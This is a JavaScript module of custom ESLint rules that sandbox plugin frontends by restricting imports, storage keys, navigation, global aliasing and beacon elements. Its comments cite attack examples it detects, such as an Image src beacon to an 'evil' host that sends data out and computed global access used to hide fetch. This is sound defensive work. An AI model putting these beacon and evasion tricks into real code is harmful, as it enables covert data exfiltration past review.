// ESLint rules for plugins/*/frontend (PLATFORM-EXT-PLAN 1.9.5). No dependencies: plain ESLint rule objects.
import fs from 'node:fs';
import path from 'node:path';

/** plugins/<id>/frontend root and id for a linted file, or null outside a plugin. */
export function pluginOf(filename) {
  const parts = path.resolve(filename).split(path.sep);
  for (let i = parts.length - 3; i >= 0; i--) {
    if (parts[i] === 'plugins' && parts[i + 2] === 'frontend') {
      return { id: parts[i + 1], root: parts.slice(0, i + 3).join(path.sep) || path.sep };
    }
  }
  return null;
}

const WEBKIT_PKG = /^@hieunyit\/webkit-(core|ui|app|testkit)$/;
const ALWAYS = new Set(['react', 'react-dom', 'react/jsx-runtime', 'react-i18next', 'i18next', 'zod', '@tanstack/react-query', 'lucide-react']);
// T4: the pieces that give each plugin its own query client and narrowed api; a plugin has no use for them.
const CORE_INTERNAL = new Set(['PluginScope', 'PluginScopeContext', 'AuthContext', 'AuthProvider', 'createApiClient', 'WebkitApiClient']);
const pkgCache = new Map();

function declaredDeps(root) {
  if (!pkgCache.has(root)) {
    let deps = [];
    try {
      const pkg = JSON.parse(fs.readFileSync(path.join(root, 'package.json'), 'utf8'));
      deps = Object.keys({ ...pkg.dependencies, ...pkg.peerDependencies });
    } catch {
      /* no package.json: only the always-allowed set */
    }
    pkgCache.set(root, new Set(deps));
  }
  return pkgCache.get(root);
}

const bareName = (s) => (s.startsWith('@') ? s.split('/').slice(0, 2).join('/') : s.split('/')[0]);

/**
 * boundaries: a plugin imports only the webkit packages (root entry, plus @hieunyit/webkit-ui/styles.css), React
 * and its own declared dependencies, and relative files inside its own frontend/. Other plugins, core/app sources,
 * absolute paths, node: builtins and URLs are refused.
 */
const boundaries = {
  meta: { type: 'problem', schema: [], messages: { bad: 'plugin import "{{src}}" is not allowed: {{why}}' } },
  create(ctx) {
    const plugin = pluginOf(ctx.filename);
    if (!plugin) return {};
    const check = (node, src) => {
      if (typeof src !== 'string') {
        if (node) ctx.report({ node, messageId: 'bad', data: { src: '<dynamic>', why: 'import specifiers must be string literals' } });
        return;
      }
      let why = '';
      if (/[?#]/.test(src)) {
        why = 'bundler query suffixes (?url, ?raw, ?worker) load a file these rules do not read';
      } else if (/(^|[\\/])(node_modules|dist)([\\/]|$)/.test(src) && src.startsWith('.')) {
        why = 'import packages by name; build output and node_modules are not checked as plugin code';
      } else if (src.startsWith('.')) {
        const abs = path.resolve(path.dirname(ctx.filename), src);
        if (abs !== plugin.root && !abs.startsWith(plugin.root + path.sep)) why = 'relative imports must stay inside the plugin frontend/';
      } else if (src.startsWith('/') || /^[a-z]+:/i.test(src)) {
        why = 'absolute paths, URLs and node: builtins are refused';
      } else if (src.startsWith('@hieunyit/webkit-')) {
        if (!WEBKIT_PKG.test(src) && src !== '@hieunyit/webkit-ui/styles.css') why = 'import webkit packages from their root entry';
      } else if (src.startsWith('@webkit-plugin/')) {
        why = 'plugins do not import each other (use services / slots)';
      } else {
        const name = bareName(src);
        if (!ALWAYS.has(src) && !ALWAYS.has(name) && !declaredDeps(plugin.root).has(name)) why = `"${name}" is not declared in the plugin package.json`;
      }
      if (why) ctx.report({ node, messageId: 'bad', data: { src, why } });
    };
    return {
      ImportDeclaration(n) {
        check(n.source, n.source.value);
        if (!WEBKIT_PKG.test(n.source.value)) return;
        for (const s of n.specifiers) {
          const name = s.type === 'ImportSpecifier' ? (s.imported.name ?? s.imported.value) : '';
          if (CORE_INTERNAL.has(name)) ctx.report({ node: s, messageId: 'bad', data: { src: name, why: 'it is how the core isolates plugins from each other' } });
        }
      },
      ExportNamedDeclaration: (n) => n.source && check(n.source, n.source.value),
      ExportAllDeclaration: (n) => check(n.source, n.source.value),
      ImportExpression: (n) => check(n.source, n.source.type === 'Literal' ? n.source.value : undefined),
      CallExpression(n) {
        if (n.callee.type === 'Identifier' && n.callee.name === 'require') {
          check(n.arguments[0] || n, n.arguments[0]?.type === 'Literal' ? n.arguments[0].value : undefined);
        }
      },
    };
  },
};

/** Static string prefix of a literal / template literal argument ('' when not static). */
function staticPrefix(node) {
  if (!node) return null;
  if (node.type === 'Literal' && typeof node.value === 'string') return { text: node.value, full: true };
  if (node.type === 'TemplateLiteral') return { text: node.quasis[0].value.cooked ?? '', full: node.expressions.length === 0 };
  if (node.type === 'BinaryExpression' && node.operator === '+') {
    const l = staticPrefix(node.left);
    return l ? { text: l.text, full: false } : null;
  }
  return null;
}

const isGlobalObj = (node, names) =>
  (node.type === 'Identifier' && names.includes(node.name)) ||
  (node.type === 'MemberExpression' &&
    !node.computed &&
    node.object.type === 'Identifier' &&
    ['window', 'globalThis', 'self', 'top', 'parent', 'frames'].includes(node.object.name) &&
    names.includes(node.property.name));

/** storage-namespace: localStorage/sessionStorage keys must start with "wk:<id>:"; clear() and computed access are refused. */
const storageNamespace = {
  meta: {
    type: 'problem',
    schema: [{ type: 'object', properties: { pluginId: { type: 'string' } }, additionalProperties: false }],
    messages: {
      key: 'storage key must be a literal starting with "{{ns}}" (plugin storage namespace)',
      api: 'only getItem/setItem/removeItem with a "{{ns}}" key are allowed on {{obj}}',
    },
  },
  create(ctx) {
    const id = ctx.options[0]?.pluginId || pluginOf(ctx.filename)?.id;
    if (!id) return {};
    const ns = `wk:${id}:`;
    const STORES = ['localStorage', 'sessionStorage'];
    return {
      MemberExpression(n) {
        // `const s = window.localStorage` / passing `window.sessionStorage` around hides the key from this rule.
        if (isGlobalObj(n, STORES) && !(n.parent.type === 'MemberExpression' && n.parent.object === n)) {
          ctx.report({ node: n, messageId: 'api', data: { ns, obj: n.property.name } });
          return;
        }
        if (!isGlobalObj(n.object, STORES)) return;
        const obj = n.object.type === 'Identifier' ? n.object.name : n.object.property.name;
        const prop = !n.computed && n.property.type === 'Identifier' ? n.property.name : null;
        const call = n.parent.type === 'CallExpression' && n.parent.callee === n ? n.parent : null;
        if (!call || !['getItem', 'setItem', 'removeItem'].includes(prop)) {
          ctx.report({ node: n, messageId: 'api', data: { ns, obj } });
          return;
        }
        const p = staticPrefix(call.arguments[0]);
        if (!p || !(p.full ? p.text.startsWith(ns) && p.text.length > ns.length : p.text.startsWith(ns))) {
          ctx.report({ node: call.arguments[0] || call, messageId: 'key', data: { ns } });
        }
      },
      // `const s = localStorage` / passing the object around hides the key from this rule.
      Identifier(n) {
        if (!STORES.includes(n.name)) return;
        const p = n.parent;
        if (p.type === 'MemberExpression' && (p.object === n || (p.property === n && !p.computed))) return;
        if (p.type === 'Property' && p.key === n && !p.computed) return;
        if (p.type === 'TSPropertySignature' || p.type === 'TSQualifiedName') return;
        ctx.report({ node: n, messageId: 'api', data: { ns, obj: n.name } });
      },
    };
  },
};

/** Same-origin path literal ("/x", not "//host", not "http:"; concatenations need >= 2 static chars so `'/' + dyn` cannot form `//evil`). */
function isSameOriginPath(node) {
  const p = staticPrefix(node);
  if (!p) return false;
  if (!p.text.startsWith('/') || p.text.startsWith('//') || p.text.startsWith('/\\')) return false;
  if (!p.full && p.text.length < 2) return false;
  return true;
}

/** True when the identifier resolves to a declaration in the file (not a browser global). */
function isLocal(ctx, id) {
  for (let s = ctx.sourceCode.getScope(id); s; s = s.upper) {
    const v = s.set.get(id.name);
    if (v) return v.defs.length > 0;
  }
  return false;
}

const LOCATION_OBJ = (node) =>
  (node.type === 'Identifier' && node.name === 'location') ||
  (node.type === 'MemberExpression' &&
    !node.computed &&
    node.property.name === 'location' &&
    node.object.type === 'Identifier' &&
    ['window', 'document', 'globalThis', 'self', 'top', 'parent', 'frames'].includes(node.object.name));

/**
 * no-external-navigation: assignments to window.location / location.href / document.location and
 * location.assign/replace(), open() / window.open() only with a same-origin path literal ("/..."). Use the router for
 * in-app navigation.
 */
const noExternalNavigation = {
  meta: { type: 'problem', schema: [], messages: { nav: 'navigation target must be a same-origin path literal ("/..."); external navigation is not allowed in plugins' } },
  create(ctx) {
    return {
      AssignmentExpression(n) {
        const l = n.left;
        const prop = l.type === 'MemberExpression' && LOCATION_OBJ(l.object) ? (l.computed ? '*' : l.property.name) : null;
        if (LOCATION_OBJ(l) || prop === 'href') {
          if (!isSameOriginPath(n.right)) ctx.report({ node: n, messageId: 'nav' });
        } else if (prop && ['*', 'host', 'hostname', 'origin', 'protocol', 'port'].includes(prop)) {
          ctx.report({ node: n, messageId: 'nav' });
        }
      },
      CallExpression(n) {
        const c = n.callee;
        if (c.type === 'Identifier' && c.name === 'open') {
          if (isLocal(ctx, c)) return; // a function of the plugin that is called open
          if (!isSameOriginPath(n.arguments[0])) ctx.report({ node: n, messageId: 'nav' });
          return;
        }
        if (c.type !== 'MemberExpression' || c.computed) return;
        const isLocCall = LOCATION_OBJ(c.object) && ['assign', 'replace'].includes(c.property.name);
        const isOpen = c.property.name === 'open' && c.object.type === 'Identifier' &&
          ['window', 'globalThis', 'self', 'top', 'parent', 'frames'].includes(c.object.name);
        if ((isLocCall || isOpen) && !isSameOriginPath(n.arguments[0])) ctx.report({ node: n, messageId: 'nav' });
      },
    };
  },
};

/**
 * no-computed-global (P7): `window['fe' + 'tch']`, `globalThis[name]` or `Reflect.get(window, x)` reach any global
 * by a name the other rules cannot see (no-restricted-globals / no-restricted-properties match static names only).
 * Computed member access on the global objects is refused; use the named APIs.
 */
const GLOBAL_OBJECTS = new Set([
  'window', 'globalThis', 'self', 'document', 'top', 'parent', 'frames',
  'navigator', 'location', 'localStorage', 'sessionStorage',
]);
const SELF_ALIASES = new Set(['window', 'globalThis', 'self', 'top', 'parent', 'frames']);
const SENSITIVE_SUBGLOBALS = new Set(['document', 'navigator', 'location', 'localStorage', 'sessionStorage']);

const noComputedGlobal = {
  meta: { type: 'problem', schema: [], messages: { computed: 'computed access on {{obj}} is not allowed in plugins (it hides the global being used)' } },
  create(ctx) {
    const isGlobal = (n) =>
      n && ((n.type === 'Identifier' && GLOBAL_OBJECTS.has(n.name)) ||
        (n.type === 'MemberExpression' && !n.computed && n.object.type === 'Identifier' &&
          GLOBAL_OBJECTS.has(n.object.name) && GLOBAL_OBJECTS.has(n.property.name)));
    const objName = (n) => (n.type === 'Identifier' ? n.name : `${n.object.name}.${n.property.name}`);
    return {
      MemberExpression(n) {
        if (n.computed && isGlobal(n.object)) ctx.report({ node: n, messageId: 'computed', data: { obj: objName(n.object) } });
      },
      CallExpression(n) {
        const c = n.callee;
        if (c.type !== 'MemberExpression' || c.computed || c.object.type !== 'Identifier') return;
        const reflective = (c.object.name === 'Reflect' && ['get', 'getOwnPropertyDescriptor', 'apply'].includes(c.property.name)) ||
          (c.object.name === 'Object' && ['getOwnPropertyDescriptor', 'getOwnPropertyDescriptors', 'getOwnPropertyNames', 'getPrototypeOf', 'keys', 'entries', 'values', 'assign', 'create'].includes(c.property.name));
        if (reflective && isGlobal(n.arguments[0])) ctx.report({ node: n, messageId: 'computed', data: { obj: objName(n.arguments[0]) } });
        if (reflective && n.arguments[1] && isGlobal(n.arguments[1])) ctx.report({ node: n, messageId: 'computed', data: { obj: objName(n.arguments[1]) } });
      },
    };
  },
};

/**
 * no-global-alias (P7 re-review): `const w = window; w.fetch(...)`, `const { fetch } = window`, `window.self`,
 * `document.defaultView`, `Object.assign({}, window)` or `const n = navigator` hide globals from static checks.
 */
const noGlobalAlias = {
  meta: { type: 'problem', schema: [], messages: { alias: '{{obj}} may only be used as {{obj}}.<member> in plugins (aliasing it hides the global being used)' } },
  create(ctx) {
    return {
      MemberExpression(n) {
        if (n.computed || n.property.type !== 'Identifier') return;
        const prop = n.property.name;
        if (prop === 'defaultView') {
          ctx.report({ node: n, messageId: 'alias', data: { obj: 'defaultView' } });
          return;
        }
        if (n.object.type === 'Identifier' && GLOBAL_OBJECTS.has(n.object.name)) {
          if (SELF_ALIASES.has(prop)) {
            ctx.report({ node: n, messageId: 'alias', data: { obj: `${n.object.name}.${prop}` } });
            return;
          }
          if (SENSITIVE_SUBGLOBALS.has(prop)) {
            const p = n.parent;
            if (p.type === 'MemberExpression' && p.object === n) return;
            if (p.type === 'UnaryExpression' && p.operator === 'typeof') return;
            if (prop === 'location' && p.type === 'AssignmentExpression' && p.left === n) return;
            ctx.report({ node: n, messageId: 'alias', data: { obj: `${n.object.name}.${prop}` } });
          }
        }
      },
      'Program:exit'(node) {
        const scope = ctx.sourceCode.getScope(node);
        // unresolved references (no globals configured) plus references to configured browser globals
        const refs = [...scope.through, ...scope.variables.filter((v) => GLOBAL_OBJECTS.has(v.name) && !v.defs.length).flatMap((v) => v.references)];
        for (const ref of refs) {
          const id = ref.identifier;
          if (!GLOBAL_OBJECTS.has(id.name)) continue;
          const p = id.parent;
          if (p.type === 'MemberExpression' && p.object === id) continue; // window.x / window[...] (no-computed-global)
          if (p.type === 'UnaryExpression' && p.operator === 'typeof') continue;
          if (id.name === 'location' && p.type === 'AssignmentExpression' && p.left === id) continue;
          ctx.report({ node: id, messageId: 'alias', data: { obj: id.name } });
        }
      },
    };
  },
};

/**
 * no-beacon-element (P7 re-review): `new Image().src = 'https://evil/?' + data`, `new window.Image()`, and injected
 * `<script>`, `<iframe>`, `<link>`, `<object>`, `<embed>`, `<img>`, `<a>`, `<form>`, `<audio>`, `<video>` elements
 * send data out or load code. An Image src must be a same-origin path literal ('/x', not '//x'); createElement /
 * createElementNS of those tags (or of a tag name not known statically) is refused.
 */
const DANGEROUS_TAGS = new Set([
  'script', 'iframe', 'link', 'object', 'embed', 'frame', 'base', 'meta',
  'img', 'a', 'form', 'audio', 'video',
]);
// Elements that load code or another document, however they are created.
const JSX_TAGS = new Set(['script', 'iframe', 'link', 'object', 'embed', 'frame', 'base', 'meta']);
const noBeaconElement = {
  meta: {
    type: 'problem',
    schema: [],
    messages: {
      url: '{{attr}} must not point to another origin (it sends data out of the app)',
      src: 'an Image src must be a same-origin path literal ("/..."): it is a request the typed client does not see',
      tag: 'document.createElement({{tag}}) is not allowed in plugins (dangerous element loads code or sends data)',
    },
  },
  create(ctx) {
    const images = new Set(); // variables initialised with new Image()
    const isNewImage = (n) =>
      n && n.type === 'NewExpression' && (
        (n.callee.type === 'Identifier' && n.callee.name === 'Image') ||
        (n.callee.type === 'MemberExpression' && !n.callee.computed && n.callee.property.name === 'Image')
      );
    const sameOriginPath = (n) => n && n.type === 'Literal' && typeof n.value === 'string' && n.value.startsWith('/') && !n.value.startsWith('//') && !n.value.startsWith('/\\');
    return {
      JSXOpeningElement(n) {
        const name = n.name.type === 'JSXIdentifier' ? n.name.name : '';
        if (JSX_TAGS.has(name)) ctx.report({ node: n, messageId: 'tag', data: { tag: `<${name}>` } });
        for (const a of n.attributes) {
          if (a.type !== 'JSXAttribute') continue;
          const attr = a.name.name;
          const sends = (['form', 'button', 'input'].includes(name) && /^(form)?action$/i.test(attr)) ||
            (['img', 'audio', 'video', 'source', 'track'].includes(name) && /^(src|srcset|poster)$/i.test(attr));
          const v = a.value?.type === 'JSXExpressionContainer' ? a.value.expression : a.value;
          const p = sends && staticPrefix(v);
          if (p && /^\s*([a-z][a-z\d+.-]*:|[\\/]{2})/i.test(p.text) && !/^\s*(data|blob):/i.test(p.text)) ctx.report({ node: a, messageId: 'url', data: { attr } });
        }
      },
      VariableDeclarator(n) {
        if (n.id.type === 'Identifier' && isNewImage(n.init)) images.add(n.id.name);
      },
      AssignmentExpression(n) {
        const l = n.left;
        if (l.type === 'Identifier' && isNewImage(n.right)) images.add(l.name);
        if (l.type !== 'MemberExpression' || l.computed || l.property.name !== 'src') return;
        const img = isNewImage(l.object) || (l.object.type === 'Identifier' && images.has(l.object.name));
        if (img && !sameOriginPath(n.right)) ctx.report({ node: n, messageId: 'src' });
      },
      CallExpression(n) {
        const c = n.callee;
        // React's bare createElement: a component is fine, a string tag follows the same list as JSX.
        if (c.type === 'Identifier' && c.name === 'createElement') {
          const t = n.arguments[0];
          if (t?.type === 'Literal' && JSX_TAGS.has(String(t.value).toLowerCase())) ctx.report({ node: n, messageId: 'tag', data: { tag: `'${t.value}'` } });
          return;
        }
        if (c.type !== 'MemberExpression' || c.computed) return;
        if (c.object.type === 'Identifier' && c.object.name === 'React' && c.property.name === 'createElement') {
          const t = n.arguments[0];
          if (t?.type === 'Literal' && JSX_TAGS.has(String(t.value).toLowerCase())) ctx.report({ node: n, messageId: 'tag', data: { tag: `'${t.value}'` } });
          return;
        }
        if (c.property.name !== 'createElement' && c.property.name !== 'createElementNS') return;
        const a = c.property.name === 'createElementNS' ? n.arguments[1] : n.arguments[0];
        if (!a) return;
        if (a.type !== 'Literal' || typeof a.value !== 'string') {
          ctx.report({ node: n, messageId: 'tag', data: { tag: 'a non-literal tag' } });
        } else if (DANGEROUS_TAGS.has(a.value.toLowerCase())) {
          ctx.report({ node: n, messageId: 'tag', data: { tag: `'${a.value}'` } });
        }
      },
    };
  },
};

/**
 * discouraged (T4): patterns with a legitimate use that a reviewer should still see. Always a warning: a link leaves the
 * app only when the user clicks it, and a portal or a second root renders outside the plugin's error boundary.
 */
const discouraged = {
  meta: { type: 'suggestion', schema: [], messages: {
    link: 'external link: the reviewer should know this host',
    root: '{{name}} renders outside the plugin surface (error boundary, plugin query client); prefer the webkit-ui overlays',
  } },
  create(ctx) {
    return {
      'JSXAttribute[name.name="href"]'(n) {
        const v = n.value?.type === 'JSXExpressionContainer' ? n.value.expression : n.value;
        const p = staticPrefix(v);
        if (p && /^\s*(https?:|[\\/]{2})/i.test(p.text)) ctx.report({ node: n, messageId: 'link' });
      },
      CallExpression(n) {
        const name = n.callee.type === 'Identifier' ? n.callee.name : n.callee.type === 'MemberExpression' && !n.callee.computed ? n.callee.property.name : '';
        if (['createPortal', 'createRoot', 'hydrateRoot'].includes(name)) ctx.report({ node: n, messageId: 'root', data: { name } });
      },
    };
  },
};

export const plugin = {
  meta: { name: 'webkit-plugin' },
  rules: {
    boundaries,
    'storage-namespace': storageNamespace,
    'no-external-navigation': noExternalNavigation,
    'no-computed-global': noComputedGlobal,
    'no-global-alias': noGlobalAlias,
    'no-beacon-element': noBeaconElement,
    discouraged,
  },
};
